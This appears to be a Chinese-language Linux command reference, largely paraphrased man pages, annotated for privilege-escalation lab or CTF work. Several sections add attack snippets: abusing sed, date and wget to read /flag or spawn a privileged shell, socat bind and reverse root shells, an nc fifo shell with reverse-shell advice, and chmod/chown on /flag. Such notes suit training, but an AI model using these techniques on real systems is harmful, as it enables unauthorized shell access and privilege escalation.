`sed` 是一个流编辑器。流编辑器用于对输入流（文件或来自管道的输入）执行基本文本转换。虽然在某些方面类似于允许脚本化编辑的编辑器（如 `ed`），但 `sed` 只对输入进行一遍处理，因此效率更高。但 `sed` 在管道中过滤文本的能力使其与其他类型的编辑器特别不同。

```sh
# 读取文件
sed '' /flag 

# 无特权 shell，为 `sed -e 'e'` 的简写
sed e
```

- `-n`, `--quiet`, `--silent`
  抑制模式空间的自动打印（默认每轮自动打印）
- `--debug`
  注释程序执行
- `-e script`, `--expression=script`
  将脚本添加到要执行的命令中（即，添加多个处理）

如果未给出 `-e`、`--expression`、`-f` 或 `--file` 选项，则第一个非选项参数被视为要解释的 *`sed` 脚本*。所有剩余参数是输入文件的名称；如果未指定输入文件，则读取标准输入。

这只是 `sed` 命令的简要概要，供已经了解 `sed` 的人作为提醒；更完整的描述必须查阅其他文档（例如 texinfo 文档）。

零地址或单地址命令
- `r filename`
  追加从 `filename` 读取的文本。
- `R filename`
  追加从 `filename` 读取的一行。每次调用该命令都会从文件中读取一行。这是 GNU 扩展。

接受地址范围的命令
- `{`
  开始一个命令块（以 `}` 结束）。
- `p`
  打印当前模式空间。（即，立即打印当前空间的所有内容）
- `s/regexp/replacement/`
  尝试将 `regexp` 与模式空间匹配。如果成功，将匹配的部分替换为 `replacement`。`replacement` 可以包含特殊字符 `&` 来引用模式空间中匹配的部分，以及特殊转义 `\1` 到 `\9` 来引用 `regexp` 中对应的匹配子表达式。

#### 地址

`sed` 命令可以不带地址，此时命令会对所有输入行执行；带一个地址时，命令仅对匹配该地址的输入行执行；带两个地址时，命令会对从第一个地址开始到第二个地址结束的闭区间内的所有输入行执行。关于地址范围，有三点需要注意：语法是 `addr1,addr2`（即地址之间用逗号分隔）；`addr1` 匹配到的行总是会被接受，即使 `addr2` 选择的是更早的行；如果 `addr2` 是正则表达式，则不会对 `addr1` 匹配到的行进行测试。

在地址（或地址范围）之后、命令之前，可以插入 `!`，表示命令仅在地址（或地址范围）**不**匹配时执行。

支持以下地址类型：

- `number`
  仅匹配指定的行 `number`（除非在命令行中指定了 `-s` 选项，否则行号会跨文件累计递增）。

- `first~step`
  匹配从行 `first` 开始的每第 `step` 行。例如，`sed -n 1~2p` 会打印输入流中所有奇数行，而地址 `2~5` 会匹配从第二行开始的每第五行。`first` 可以为零；在这种情况下，`sed` 的行为就像它等于 `step` 一样。（这是一个扩展。）

- `$`
  匹配最后一行。

- `/regexp/`
  匹配与正则表达式 `regexp` 匹配的行。匹配在当前模式空间上执行，模式空间可以通过 `s///` 等命令修改。

- `\c regexp c`
  匹配与正则表达式 `regexp` 匹配的行。`c` 可以是任意字符。

#### 示例

```sh
# 空脚本，自动打印将逐行输出文件
sed '' file

# 抑制自动打印，使用打印当前模式空间脚本逐行打印
sed -n 'p' file

# 抑制自动打印，逐行打印文件地址范围 10-20行
sed -n '10, 20p' file
```

### fold - 将每个输入行换行以适合指定宽度

```sh
fold [OPTION]... [FILE]...
```

将每个 `FILE` 中的输入行换行，并写入标准输出。

没有 `FILE`，或 `FILE` 为 `-` 时，读取标准输入。

- `-b`、`--bytes`  
  按字节而非列计数

- `-c`、`--characters`  
  按字符而非列计数

- `-s`、`--spaces`  
  在空白后断行，或在长度大于 `WIDTH` 的单词中断行

- `-w`、`--width=WIDTH`  
  使用 `WIDTH` 列而不是 80 列

## 文本编辑器


## 手册

### man —— 系统参考手册的接口

https://www.man7.org/linux/man-pages/man1/man.1.html


```sh
man [man options] [[section] page ...] ...
man -k [apropos options] regexp ...
man -K [man options] [section] term ...
man -f [whatis options] page ...
man -l [man options] file ...
man -w|-W [man options] page ...
```

手册页存储在集中式数据库中，位于 `/usr/share/man` 目录

参数：
- `-k, --apropos [关键词]`  
	以正则表达式搜索关键词的简要描述和手册页名称，并打印所有匹配项。与 [`apropos`] 命令功能大致相同。

例：
```sh
# 查看 ascii 码进制映射
man ascii

# 搜索关键词
man -k 关键词
```
	
------

手册页操作：
用方向键和 PgUp/PgDn 在手册页中滚动。阅读完手册页后，按 `q` 退出。

用 `/` 搜索。搜索后，按 `n` 跳到下一个结果，按 `N` 跳到上一个结果。除了 `/`，使用 `?` 向后搜索

### apropos - 搜索手册页的名称和描述

https://man7.org/linux/man-pages/man1/apropos.1.html

```sh
apropos [-dalv?V] [-e|-w|-r] [-s list] [-m system[,...]] [-M path]
[-L locale] [-C file] keyword ...
```

例
```sh
# 搜索关键词
apropos 关键词
```

## 加密哈希

### cksum - 计算并验证文件校验和

https://www.man7.org/linux/man-pages/man1/cksum.1.html

```bash
cksum [OPTION]... [FILE]...
```

打印或验证校验和。默认使用 32 位 `CRC` 算法。

未指定 `FILE`，或 `FILE` 为 `-` 时，读取标准输入。

长选项的必需参数对短选项同样是必需的。

- `-a, --algorithm=TYPE`：选择要使用的摘要类型。参见下文 `DIGEST`
- `--base64`：输出 `base64` 编码的摘要，而非十六进制
- `-c, --check`：从各 `FILE` 中读取校验和并检查
- `-l, --length=BITS`：摘要长度（以位为单位）；对于 `blake2b`，不得超过最大大小且必须是 8 的倍数；对于 `sha2` 或 `sha3`，必须为 224、256、384 或 512
- `--raw`：输出原始二进制摘要，而非十六进制
- `--tag`：创建 BSD 风格校验和（默认）
- `--untagged`：创建反转风格校验和，不带摘要类型
- `-z, --zero`：以 `NUL` 而非换行结束每个输出行，并禁用文件名转义

**以下五个选项仅在验证校验和时有用：**

- `--ignore-missing`：不因文件缺失而失败或报告状态
- `--quiet`：不为每个成功验证的文件打印 `OK`
- `--status`：不输出任何内容，状态码表示成功
- `--strict`：对格式不正确的校验和行以非零状态退出
- `-w, --warn`：对格式不正确的校验和行发出警告

- `--debug`：指示所使用的实现
- `--help`：显示此帮助并退出
- `--version`：输出版本信息并退出

**`DIGEST` 决定摘要算法和默认输出格式：**

- `sysv`（等价于 `sum -s`）
- `bsd`（等价于 `sum -r`）
- `crc`（等价于 `cksum`）
- `crc32b`（仅可通过 `cksum` 使用）
- `md5`（等价于 `md5sum`）
- `sha1`（等价于 `sha1sum`）
- `sha2`（等价于 `sha{224,256,384,512}sum`）
- `sha3`（仅可通过 `cksum` 使用）
- `blake2b`（等价于 `b2sum`）
- `sm3`（仅可通过 `cksum` 使用）

检查时，输入应为该程序或等效独立程序的先前输出。

## 时间

### date - 打印或设置系统日期和时间

https://www.man7.org/linux/man-pages/man1/date.1.html

```sh
date [OPTION]... [+FORMAT]
date [OPTION]... MMDDhhmm[[CC]YY][.ss]
```

按给定 FORMAT 显示日期和时间。使用 `-s`，或使用 `MMDDhhmm[[CC]YY][.ss]`，先设置日期和时间。

```sh
date -f /flag
```

参数

- `-d, --date=STRING`  
    显示由 STRING 描述的时间，而非“现在”

- `-f, --file=DATEFILE`  
    类似 `--date`；对 DATEFILE 的每一行执行一次；如果 DATEFILE 为 `-`，则从标准输入读取名称
    > 信息泄露

## 用户权限

### chpasswd - 批量更新密码

https://www.man7.org/linux/man-pages/man8/chpasswd.8.html

```sh
chpasswd [options]
```

`chpasswd` 命令从标准输入读取用户名和密码对列表，并使用这些信息更新一组现有用户。每一行的格式为：

```text
user_name:password
```

默认情况下，密码必须以明文提供，并由 `chpasswd` 加密。如果存在密码老化信息，也会更新它。


### passwd

https://www.man7.org/linux/man-pages/man1/passwd.1.html

```sh
passwd [options] [LOGIN]
```

passwd 用于更新用户的身份验证令牌。

passwd 命令启用了 SUID（保存用户 ID）。当执行 passwd 命令时，当前生效的有效用户 ID（EUID）会被复制到保存用户 ID（即 root）。因此，通过这种技术，普通用户账户可以更新其在 /etc/shadow 文件中的密码。

具有 root 权限才能更改其他所有用户的密码

### chage

`chage [options] [LOGIN]`

修改密码更改之间的天数以及上次密码更改的日期。系统使用这些信息来确定用户何时需要更改密码。

### gpasswd - 管理 /etc/group and /etc/gshadow

https://www.man7.org/linux/man-pages/man1/gpasswd.1.html

```sh
gpasswd [option] group
```

### newgrp - 登录到新组

```sh
newgrp [-] [group]
```

`newgrp` 命令用于在登录会话期间更改当前的组 ID。

```sh
newgrp root
```

### sg

`sg target_group 'id'`
输入组密码，在当前 Shell 的“有效组 ID”会切换到目标组，用于执行单条命令。


## 文件 ACL

### getfacl 
### setfacl 

## 文件权限

### chmod — 更改文件模式位

```sh
chmod [OPTION]... MODE[,MODE]... FILE...
chmod [OPTION]... OCTAL-MODE FILE...
chmod [OPTION]... --reference=RFILE FILE...
```

`chmod` 根据 `mode` 更改每个给定文件的文件模式位，`mode` 可以是表示要进行的更改的符号表示，也可以是表示新模式位位模式的八进制数。

符号模式的格式为 `[ugoa...][[-+=][perms...]...]`，其中 `perms` 要么是集合 `rwxXst` 中的零个或多个字母，要么是集合 `ugo` 中的单个字母。可以给出多个符号模式，以逗号分隔。

```sh
# 设置全权限
# 符号表示
chmod a+rwxs /flag
# 数字表示
chmod 6777 /flag
```

```sh
# 最短读取权限
# 创建目标文件的软链接
ln -s /flag f
# 修改权限为 other read
chmod 4 f
```

### chown — 更改文件所有者和组

https://man7.org/linux/man-pages/man1/chown.1.html

```sh
chown [OPTION]... [OWNER][:[GROUP]] FILE...
chown [OPTION]... --reference=RFILE FILE...
```

`chown` 更改每个给定文件的用户和/或组所有权。

```sh
chown hacker:hacker /flag
```

## json

### jq —— 修改或转换 JSON

https://manpages.ubuntu.com/manpages/tenacious/man1/jq.1.html

```sh
jq [options...] filter [files...]
```

```console
# 使用 `.key` 访问 value
$ jq .b <<< '{"a":"1","b":"2"}'
"2"
```

- `--slurp / -s`  
    修改过滤器为整个流，而非默认的 JSON 对象

- `--raw-input / -R`  
    传递字符串到过滤器，而非默认的 JSON 格式。
    如果与 `--slurp` 一起使用，则整个输入将作为一个长字符串传递给过滤器。

- `--raw-output / -r`  
    若过滤器的结果是字符串，则直接写入标准输出，不进行 JSON 字符串格式化

格式化与转义 `@foo`
- `@html`
- `@uri`
- `@base64`

```console
# 使用 jq 的普通字符串参数，对字符串进行 uri 编码
$ echo -n 'foo bar' | jq -sRr @uri
foo%20bar
```

## 网络

### sshuttle - sshuttle 文档

```sh
sshuttle [options] -r [username@]sshserver[:port] <subnets ...>
```

```sh
# 待测试：SSH 代理
sshuttle -r [username@]sshserver[:port] <subnets ...>
```

`sshuttle` 可从本机创建到任意可通过 SSH 连接的远程服务器的 VPN 连接，前提是该服务器安装了足够新的 Python。

本地机器必须具有 root 访问权限，服务器上可使用普通账户。

可以在单台客户端机器上同时多次运行 `sshuttle`，每次连接不同服务器，因此可同时处于多个 VPN 中。

若在路由器上运行，`sshuttle` 可为整个子网将流量转发到 VPN。

- `-r <[username@]sshserver[:port]>, --remote=<[username@]sshserver[:port]>`  
    远程主机名以及可选的用户名和 SSH 端口号，用于连接远程服务器。例如 `example.com`、`<testuser@example.com>`、`<testuser@example.com>:2222` 或 `example.com:2244`。此主机名传给 `ssh`，因此会识别 `~/.ssh/config` 中配置的别名和设置。


### wget - 非交互式网络下载器

https://man7.org/linux/man-pages/man1/wget.1.html

```sh
wget [option]... [URL]...
```

```sh
# 读取本地文件，但由于作为 host 导致规范化为小写
wget -i /flag

# 特权 shell
echo -e '#!/bin/bash -p\n/bin/sh -p 1>&0' > thescript
chmod a+x thescript
wget --use-askpass=/home/hacker/thescript not_used
# 等效参数
wget -e '--use-askpass=/home/hacker/thescript' not_used
```

参数
- `-e command`, `--execute command`  
    将命令执行为 `.wgetrc` 中的一部分。
    > 设置其他参数

- `--no-verbose` 关闭详细输出
- `-i file, --input-file=file`
	从本地或外部文件中读取 URL。如果将-指定为文件，则 URL 将从标准输入中读取。（使用./-从名为-的文件中逐字读取。）
	> 字母自动转为小写。

- `-O file, --output-document=file`
	文档不会被写入到相应的文件中，而是所有文档将被连接在一起并写入到 `file` 中。如果将-用作 `file`，文档将被打印到标准输出，禁用链接转换。（使用./-将文档实际打印到名为-的文件中。）

	使用`-O` 的意图并非仅仅是“使用 `URL` 中的文件名而不是 `file`”；它更类似于 shell 重定向：`wget -O file http://foo` 的意图是像 `wget -O - http://foo > file` 一样工作；file 将被立即截断，所有下载的内容都将写入其中。

- `-r`
	递归下载

- `-l inf`
	无限深度

- `-nH`
	不创建以主机名命名的文件夹

- `-c`
	断点续传

- `ftp://用户名:密码@主机`
	使用 ftp 协议下载

- `--use-askpass=command`  
    使用指定的命令提示用户和密码。
    > 需可执行脚本文件的绝对路径

### socat - 多用途中继 (SOcket CAT)

http://www.dest-unreach.org/socat/doc/socat.html

https://www.man7.org/linux/man-pages/man1/socat.1.html

```sh
socat [options] <address> <address>
socat -V
socat -h[h[h]] | -?[?[?]]
filan
procan
```

`socat` 是一个基于命令行的实用程序，它建立两个双向字节流，并在它们之间传输数据。由于这些流可以由大量不同类型的数据接收器和数据源（参见地址类型）构造，并且可以对这些流应用许多地址选项，因此 `socat` 可用于许多不同目的。

```sh
# 服务器普通监听
socat \
TCP4-LISTEN:5558,fork \
-
```

```sh
# 客户端普通连接到服务器
socat \
- \
TCP4:localhost:5556
```
- 在 STDIO `-` 与到主机 `localhost` 端口 `5556` 的 `TCP4` 连接之间传输数据


```sh
# 立足点服务器创建特权 shell
socat \
TCP4-LISTEN:5556,fork \
EXEC:'"chroot --userspec=root:root / /bin/sh"',pty,stderr
```
- 接受连接 `TCP4-LISTEN` 并为每个连接 `fork` 新子进程
- 为了 `EXEC` 程序，子进程 `chroot` 到 `/`，设置真实 id 到 root，然后启动 `/bin/sh`  
    > 注意 `EXEC` 将空格作为参数分隔符，`chroot` 的空格使用 `"` 转义（从而作为本身，而不是 `EXEC` 的分隔符）
- `Socat` 和 `/bin/sh` 通过伪 tty（`pty`）通信
- `/bin/sh` 的 `stderr` 重定向到 `stdout`，因此其错误消息通过 `socat` 传输到连接的客户端

```sh
# 立足点客户端创建反向 shell
socat \
TCP-CONNECT:localhost:5558 \
EXEC:'"/bin/sh -p"',pty,ctty,setsid
```
- `EXEC` 一个到服务器的 tcp 连接。
	- 使用 `pty` 通信，使其成为控制 tty（`ctty`），并让此 pty 成为新进程组的所有者（`setsid`）

```sh
# EXEC 特权 shell
socat \
- \
EXEC:'"/bin/sh -p"',pty,ctty,sid
```

```sh
# SYSTEM 无特权 shell
socat \
- \
SYSTEM:'"/bin/sh -p"',pty,ctty,sid
```

#### 地址规范

从 `socat` 1.5.0 及更高版本开始，词法分析尝试有意义地处理引号和括号，并允许转义特殊字符。如果找到字符 `{`、`[`、`'` 之一，则查找相应的结束字符 `}`、`]`、`'`；它们也可以嵌套。在这些结构内，`socat` 的特殊字符和字符串 `:`、`,`、`!!` 不会被特殊处理。所有这些字符和字符串都可以用 `\` 或在 `""` 内转义。

#### 地址类型

##### `TCP-LISTEN:<port>`

```
TCP-LISTEN:<port>
```

在 `<port>` [TCP 服务] 上监听并接受 TCP/IP 连接。IP 版本为 4，或由地址选项 `pf`、`socat` 选项（`-4`、`-6`）或环境变量 `SOCAT_DEFAULT_LISTEN_IP` 指定。注意，打开此地址通常会阻塞直到客户端连接。  
选项组：`FD`、`SOCKET`、`LISTEN`、`CHILD`、`RANGE`、`IP4`、`IP6`、`TCP`、`RETRY`  
有用选项：`crnl`、`fork`、`bind`、`range`、`tcpwrap`、`pf`、`max-children`、`backlog`、`accept-timeout`、`mss`、`su`、`reuseaddr`、`retry`、`cool-write`  
另请参阅：`TCP4-LISTEN`、`TCP6-LISTEN`、`UDP-LISTEN`、`SCTP-LISTEN`、`UNIX-LISTEN`、`OPENSSL-LISTEN`、`TCP-CONNECT`

##### `TCP4-LISTEN:<port>`

```
TCP4-LISTEN:<port>
```

类似 `TCP-LISTEN`，但仅支持 IPv4 协议（示例）。  
选项组：`FD`、`SOCKET`、`LISTEN`、`CHILD`、`RANGE`、`IP4`、`TCP`、`RETRY`

##### `TCP6-LISTEN:<port>`

```
TCP6-LISTEN:<port>
```

类似 `TCP-LISTEN`，但仅支持 IPv6 协议。  
额外有用选项：`ipv6only`  
选项组：`FD`、`SOCKET`、`LISTEN`、`CHILD`、`RANGE`、`IP6`、`TCP`、`RETRY`

#### `SHELL:<shell-command>`, `SHELL`

```
SHELL:<shell-command>
SHELL
```

> 失败，此地址或不存在

派生一个子进程，使其与父进程建立通信，并使用配置的 shell（`$SHELL`）调用指定程序。注意 `<shell-command>` [字符串] 不得包含 `,` 或 `!!`，并且 `:` 和 shell 元字符可能需要保护。程序成功启动后，`socat` 将数据写入进程的 `stdin`，并从其 `stdout` 读取。  
不带参数调用时，这会打开交互式 shell。  
选项组：`FD`、`SOCKET`、`EXEC`、`FORK`、`TERMIOS`  
有用选项：`path`、`fdin`、`fdout`、`chroot`、`su`、`su-d`、`nofork`、`socktype`、`pty`、`stderr`、`ctty`、`setsid`、`pipes`、`umask`、`sigint`、`sigquit`  
另请参阅：`EXEC`、`SYSTEM`

#### `SYSTEM:<shell-command>`

```
SYSTEM:<shell-command>
```

> 降权 shell

派生一个子进程，使其与父进程建立通信，并使用 `system()` 调用指定程序。请注意 `<shell-command>` [字符串] 不得包含 `,` 或 `!!`，并且 shell 元字符可能需要保护。程序成功启动后，`socat` 将数据写入进程的 `stdin`，并从其 `stdout` 读取。  
选项组：`FD`、`SOCKET`、`EXEC`、`FORK`、`TERMIOS`  
有用选项：`path`、`fdin`、`fdout`、`chroot`、`su`、`su-d`、`nofork`、`socktype`、`pty`、`stderr`、`ctty`、`setsid`、`pipes`、`umask`、`sigint`、`sigquit`、`netns`  
另请参阅：`EXEC`、`SHELL`

#### `EXEC:<command-line>`

```
EXEC:<command-line>
```

派生一个子进程，使其与父进程建立通信，并使用 `execvp()` 调用指定程序。`<command-line>` 是简单命令，参数由单个空格分隔。如果程序名包含 `/`，最后一个 `/` 之后的部分作为 `ARGV[0]`。如果程序名是相对路径，则适用 `execvp()` 通过 `$PATH` 查找程序的语义。程序成功启动后，`socat` 将数据写入进程的 `stdin`，并从其 `stdout` 读取；默认使用由 `socketpair()` 生成的 UNIX 域套接字。（示例）  
选项组：`FD`、`SOCKET`、`EXEC`、`FORK`、`TERMIOS`  
有用选项：`path`、`fdin`、`fdout`、`chroot`、`su`、`su-d`、`nofork`、`socktype`、`pty`、`stderr`、`ctty`、`setsid`、`pipes`、`umask`、`login`、`sigint`、`sigquit`、`netns`  
另请参阅：`SYSTEM`、`SHELL`

#### 地址选项

地址选项可应用于地址规范，以影响打开地址的过程以及所得数据通道的属性。

##### FORK 选项组

EXEC 或 SYSTEM 地址使用子进程调用程序，并在 `socat` 与程序之间传输数据。

- `pty`  
    使用伪终端与子进程建立通信，而不是套接字对。使用可用机制创建 pty。如果 `openpty` 和 `ptmx` 都可用，则使用 `ptmx`，因为这是 POSIX 兼容的（示例）。

- `ctty`  
    使 pty 成为子进程的控制 tty（示例）。

- `stderr`  
    通过使 stderr 成为 stdout 的 `dup()`，将子进程的 stderr 定向到其输出通道（示例）。

##### SHELL 地址的选项

- `shell=<filename>`  
    使用指定的可执行文件覆盖默认 shell，例如 `/bin/dash`。还会设置 `SHELL` 环境变量。

### `whois` - whois 目录服务客户端

```sh
whois [ { -h | --host } HOST ] [ { -p | --port } PORT ] [ -abBcdGHIKlLmMrRx ] [ -g SOURCE:FIRST-LAST ] [ -i ATTR[,ATTR]... ] [ -s SOURCE[,SOURCE]... ] [ -T TYPE[,TYPE]... ] [ --verbose ] [ --no-recursion ] OBJECT
whois -q KEYWORD
whois -t TYPE
whois -v TYPE
whois --help
whois --version
```

从数据库中搜索对象

选项
- `-h` `HOST`, `--host=HOST`  
  连接到 `HOST`。

```sh
# 从 ripe 数据库中查询 IP
whois -h whois.ripe.net 1.1.1.1
```

### ncat

[手册](https://nmap.org/book/ncat-man.html)

https://www.man7.org/linux/man-pages/man1/ncat.1.html

```sh
ncat [OPTIONS...] [hostname] [port]
```

参数：
- `-l, --listen`  
	绑定并监听传入连接
- `-e, --exec <command>`
	Executes the given command
- `-v` 
	信息详细程度，重复多次提高详细程度
- `--output 文件名`
	保存信息到文件

聆听模式示例

1. 创建文件
	```http
	HTTP/1.1 200 OK

	<html>
		<body>
			<h1> from ncat </h1>
		</body>
	</html>
	```

2. 使用 ncat 监听并返回文件设置的响应
	```sh
	ncat -l localhost 8080 < helloy.http
	```
	```powershell
	type helloy.http | ncat -l localhost 8080
	```

### nc - TCP/UDP 连接

https://manpages.ubuntu.com/manpages/stonking/man1/nc_openbsd.1.html

```sh
nc [-46bCDdFhklNnrStUuvZz]
   [-I length]
   [-i interval]
   [-M ttl]
   [-m minttl]
   [-O length]
   [-P proxy_username]
   [-p source_port]
   [-q seconds]
   [-s sourceaddr]
   [-T keyword]
   [-V rtable]
   [-W recvlimit]
   [-w timeout]
   [-X proxy_protocol]
   [-x proxy_address[:port]]
   [destination] [port]
```
- 此版 netcat 没有 `-c` 或 `-e` 选项

`nc`（或 `netcat`）实用程序可用于几乎所有涉及 TCP、UDP 或 UNIX 域套接字的事情。它可以打开 TCP 连接、发送 UDP 数据包、监听任意 TCP 和 UDP 端口、进行端口扫描，并同时处理 IPv4 和 IPv6。
> 默认使用 TCP 连接


```sh
# 监听 1234 端口上的连接
nc -l 1234

# 连接到 ip 127.0.0.1 端口 1234
nc 127.0.0.1 1234
```

```sh
# 文档 shell 示例，简化移除 cat
rm -f /tmp/f; mkfifo /tmp/f &&
</tmp/f /bin/sh -i 2>&1 | nc -l 127.0.0.1 1234 >/tmp/f
```
- 创建 fifo（命令输入中转）
- 将 fifo 的中转输入复制为交互式 sh 的 stdin（fifo -> sh 命令输入）
- 将 sh 的输出发送到监听 nc（sh -> nc 执行输出）
- 将 nc 的输出写入 fifo（nc -> fifo 命令输入到中转）
> 反向 shell 仅需移除 nc 的 `-l` 参数

参数：

- `-u`  
    使用 UDP 而不是 TCP。

- `-w timeout`  
    无法建立或空闲的连接在 `timeout` 秒后超时。`-w` 标志对 `-l` 选项没有影响，即无论是否带有 `-w` 标志，`nc` 都将永远监听连接。默认没有超时。

- `-k`  
    当连接完成后，继续监听另一个连接。需要 `-l`。与 `-u` 选项一起使用时，服务器套接字不会连接，并且可以接收来自多个主机的 UDP 数据报。

- `-l`  
    监听传入连接，而不是向远程主机发起连接。要监听的 `destination` 和 `port` 可以指定为非可选参数，也可以分别使用 `-s` 和 `-p` 选项指定。此外，使用 `-w` 选项指定的任何超时都会被忽略。

- `-p source_port`  
    指定 `nc` 应使用的源端口，受权限限制和可用性约束。
    > 在 `-l` 模式下，仅指定 `-p` 端口时，监听本地。
    > `nc -l localhost 1234` -> `nc -l -p 1234`

- `-N`  
    在输入遇到 EOF 后对网络套接字执行 [shutdown(2)]。某些服务器需要这样做才能完成它们的工作。

- `-v`  
    生成更详细的输出。

## 日志与交互记录

### journalctl - Print log entries from the systemd journal

https://man7.org/linux/man-pages/man1/journalctl.1.html

```sh
journalctl [OPTIONS...] [MATCHES...]
```

### script - 制作终端会话的 typescript

```sh
script [options] [file] [-- command [argument...]]
```

`script` 会制作终端会话中所有内容的 typescript。终端数据以原始形式存储到日志文件，计时信息存储到另一个（可选的）结构化日志文件。

```sh
# 命令型：作为目标程序包装器，记录交互
script -q /tmp/log -c "/target_program"

# 终端型：记录所有交互，关闭双重回显，显式设置记录参数
script -q --echo never --log-io /tmp/io
```

选项
- `-a`, `--append`  
  将输出追加到 `file` 或 `typescript`，保留先前内容。

- `-c`, `--command` `command`  
  运行 `command`，而不是交互式 shell。这使脚本可以轻松捕获那些在 stdout 不是 tty 时行为不同的程序的输出。除了使用 `-c` 选项，也可以在双短横线（`--`）之后指定 `command`。
  > 无伪终端的双重回显

- `-E`, `--echo` `when`  
  此选项控制会话伪终端从端的 `ECHO` 标志。支持的模式为 `always`、`never` 或 `auto`。 
  > 终端型，若输出则双重回显，若不输出则不被记录。需搭配显式记录参数
  
  - `auto` 默认值：伪终端从端启用 `ECHO`；如果当前标准输入是终端，则对其禁用 `ECHO` 以防止双重回显；如果当前标准输入不是终端（例如管道：`echo date | script`），则保持伪终端从端启用 `ECHO`，使标准输入数据在记录到会话日志的同时也显示在屏幕上。
  
  - `never` 模式会影响会话输出日志的内容，因为用户输入不会在输出中重复。

- `-B`, `--log-io` `file`  
  将输入和输出记录到同一个 `file`。注意，仅当同时指定 `--log-timing` 时此选项才有意义，否则无法从日志 `file` 中分离输出流和输入流。
  > 设置显式记录参数时，不应再设置原 `file` 参数

- `-T`, `--log-timing` `file`  
  将计时信息记录到 `file`。

- `-q`, `--quiet`  
  安静模式（不向标准输出写入开始和完成消息）。

## 字体


### fc-cache — 构建字体信息缓存文件

```sh
fc-cache [ -cEfrsvVh ] [ --chroot root ] [ --error-on-no-fonts ] [ --force ] [ --really-force ] [ -y dir | --sysroot dir ] [ --system-only ] [ --verbose ] [ --version ] [ --help ] [ dir ... ]
```

`fc-cache` 扫描系统上的字体目录，并为使用 fontconfig 处理字体的应用程序构建字体信息缓存文件。

如果未给定目录参数，`fc-cache` 会使用当前字体配置中的每个目录。每个目录都会被扫描，以查找 FreeType 可读取的字体文件。随后会创建一个缓存，其中包含每个字体的属性及关联的文件名。此缓存用于在使用 fontconfig 库时加快应用程序启动速度。

请注意，`fc-cache` 必须针对每种架构执行一次，以生成为该架构定制的字体信息。


选项

- `-f --force`  
    强制重新生成看似最新的缓存文件，覆盖时间戳检查。

- `-r --really-force`  
    删除所有现有缓存文件并重新扫描。

- `-s --system-only`  
    仅扫描系统级目录，省略用户主目录中的位置。

- `-v --verbose`  
    忙碌时显示状态信息。

```sh
# 目录中新增字体后刷新，查看进度信息
fc-cache -fv
```

### fc-list — 列出可用字体

```sh
fc-list [ -vVh ] [ --verbose ] [ -f format | --format format ] [ -q | --quiet ] [ --version ] [ --help ]
[ pattern [ element ... ] ]
```

`fc-list` 列出系统中可供使用 fontconfig 的应用程序使用的字体和样式。如果指定了任何元素，则只打印这些元素。否则，除非请求详细输出，否则打印字体族和样式。

```sh
# 查看字体是否被正确应用，虽然 fc-list 拥有其匹配功能，但简单使用 grep
fc-list | grep 字体名
```

## 终端

### tput - 初始化终端、使用其能力或查询 terminfo 数据库

https://man7.org/linux/man-pages/man1/tput.1.html

```
tput [-v] [-T terminal-type] {cap-code [parameter ...]} ...
tput [-v] [-T terminal-type] [-x] clear
tput [-v] [-T terminal-type] init
tput [-v] [-T terminal-type] reset
tput [-v] [-T terminal-type] longname
tput [-v] -S
tput [-v] -V
```

`tput` 使用 `terminfo` 库和数据库，使终端特定的能力和信息可供 shell 使用，用于初始化或重置终端，或者报告当前（或指定）终端类型的描述。终端能力通过 `cap-code` 访问。

`terminfo(5)` 详细讨论了终端能力，并给出了标准化 `cap-code` 的完整列表。`user_caps(5)` 介绍了其他广泛使用但非标准的能力。


`tput` 作为 `ncurses`（new curses）项目的一部分

> python 的 curses 模块提供 curses 库的接口，匹配 ncurses 的 API

### `infocmp` - 比较或打印 `terminfo` 描述

https://man.archlinux.org/man/infocmp.1m

```sh
infocmp [-1cCdDeEFgGiIKlLnpqrtTuUVWx] [-A directory] [-B directory] [-Q encoding] [-R subset] [-s key] [-v level] [-w width] [terminal-type ...]
```

`infocmp` 从 `terminfo` 数据库中的已编译条目报告人类可读的终端类型描述，支持多种可选格式；它也可以比较这些条目，并通过引用其他条目的内容重写某个条目，以替换 `use` 表达式。一个 `terminfo` 条目由一个或多个终端类型标识符、终端类型的人类可读描述，以及描述其编程接口的终端能力列表组成。在所有情况下，程序都会先报告布尔值能力，再报告数值能力，最后报告字符串值能力。

```sh
# 查看终端能力信息
infocmp
```

## 环境

### env - 在修改后的环境中运行程序

```sh
env [OPTION]... [-] [NAME=VALUE]... [COMMAND [ARG]...]
```

在环境中将每个 `NAME` 设置为 `VALUE`，并运行 `COMMAND`。


```sh
# 在“干净环境”下，确保只从系统目录找到工具链组件，或栈对齐
env -i PATH=/usr/bin:/bin`
```

```sh
# 交互 shell
env /bin/sh -p
```

- `-a, --argv0=ARG`  
    将 `ARG` 作为 `COMMAND` 的第零个参数传递

- `-i, --ignore-environment`  
    以空环境开始


单独的 `-` 意味着 `-i`。如果没有 `COMMAND`，则打印结果环境。

## 汇编、编译、二进制文件信息

### patchelf - 修改 ELF 文件

https://man.archlinux.org/man/extra/patchelf/patchelf.1.en

```sh
patchelf OPTION FILE ...
```

PatchELF 是一个用于修改现有 ELF 可执行文件和库的简单工具。它可以更改可执行文件的动态加载器（“ELF 解释器”），并更改可执行文件和库的 RPATH。

给定的单个选项作用于每个 `FILE`，原地编辑。

任何接受字符串参数的选项也可以通过给参数加上 `@` 前缀来从文件读取参数。参见“示例”。

- `--set-rpath RUNPATH`  
    将可执行文件或库的 `DT_RUNPATH` 更改为 `RUNPATH`。

### strip - 从对象文件中丢弃符号

https://sourceware.org/binutils/docs/binutils/strip.html

```sh
strip [OPTIONS] objfile...
```

`GNU` `strip` 会丢弃目标文件 `objfile` 中的所有符号。目标文件列表可以包括归档文件。必须至少给出一个目标文件。

`strip` 修改其参数中指定的文件，而不是以不同名称写入修改后的副本。

### ldconfig - 配置动态链接器运行时绑定

https://man.archlinux.org/man/ldconfig.8.en

```sh
/sbin/ldconfig [-nNvVX] [-C cache] [-f conf] [-r root] [-t tunconf] directory ...
/sbin/ldconfig -l [-v] library ...
/sbin/ldconfig -p
```

`ldconfig` 为在命令行指定目录、`/etc/ld.so.conf` 文件以及受信任目录 `/lib` 和 `/usr/lib` 中找到的最新共享库创建必要的链接和缓存。在某些 64 位架构（如 x86-64）上，`/lib` 和 `/usr/lib` 是 32 位库的受信任目录，而 `/lib64` 和 `/usr/lib64` 用于 64 位库。

缓存由运行时链接器 `ld.so` 或 `ld-linux.so` 使用。`ldconfig` 在确定应更新哪些版本的链接时，会检查所遇到库的头和文件名。`ldconfig` 通常应由超级用户运行，因为它可能需要对某些 root 拥有的目录和文件具有写权限。

